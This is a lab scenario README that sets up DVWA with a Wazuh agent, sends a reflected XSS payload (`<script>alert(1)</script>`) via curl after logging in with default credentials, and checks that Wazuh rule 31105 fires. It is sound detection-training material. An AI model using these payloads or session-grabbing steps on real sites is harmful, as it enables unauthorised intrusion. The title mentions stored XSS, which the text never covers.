# Scenario 06: Reflected & Stored XSS (DVWA)

**MITRE ATT&CK technique:** T1059.007 - JavaScript / T1190 - Exploit Public-Facing Application
**Target:** DVWA (`vulnerables/web-dvwa`), security level: low
**Difficulty:** beginner

## Setup

```bash
cd scenarios/06-dvwa-xss
vagrant up
ANSIBLE_HOST_KEY_CHECKING=False ansible-playbook -i inventory.ini ../../ansible/wazuh-agent.yml \
  -e wazuh_manager_ip=192.168.56.5
```

Wire DVWA's mounted Apache access log into `/var/ossec/etc/ossec.conf` on `dvwa-xss-host`:

```bash
vagrant ssh dvwa-xss-host -c "
sudo sed -i 's|</ossec_config>|  <localfile>\n    <log_format>apache</log_format>\n    <location>/var/log/dvwa-apache/access.log</location>\n  </localfile>\n</ossec_config>|' /var/ossec/etc/ossec.conf
sudo systemctl restart wazuh-agent
"
```

Initialize DVWA in your browser (`http://192.168.56.25`, `admin` / `password` -> **Create / Reset Database** -> set **DVWA Security** to **Low**).

## Attack walkthrough (from Kali)

1. **Extract `PHPSESSID` in Kali:**
   ```bash
   TOKEN=$(curl -s -c /tmp/dvwa.cookies http://192.168.56.25/login.php | grep -oP "user_token' value='\K[^']+")
   curl -s -b /tmp/dvwa.cookies -c /tmp/dvwa.cookies -L -d "username=admin&password=password&Login=Login&user_token=${TOKEN}" http://192.168.56.25/login.php > /dev/null
   PHPSESSID=$(grep PHPSESSID /tmp/dvwa.cookies | awk '{print $7}')
   ```

2. **Send a Reflected XSS payload:**
   ```bash
   curl -s -b "PHPSESSID=${PHPSESSID}; security=low" \
     "http://192.168.56.25/vulnerabilities/xss_r/?name=%3Cscript%3Ealert(1)%3C%2Fscript%3E" | grep -o "<script>alert(1)</script>"
   ```
   **Expected output:** `<script>alert(1)</script>` (reflected unescaped in the HTML response).

## What Wazuh should show

- Built-in Wazuh rule **31105** (`XSS (Cross Site Scripting) attempt.`, level 6, `web,accesslog,attack` groups) fires when `<script>` hits `/var/log/dvwa-apache/access.log`.
- Check **Security Events** at `https://192.168.56.5:443` filtered by `rule.id: 31105` or `agent.name: dvwa-xss-target`.

## Cleanup

```bash
vagrant destroy -f
```
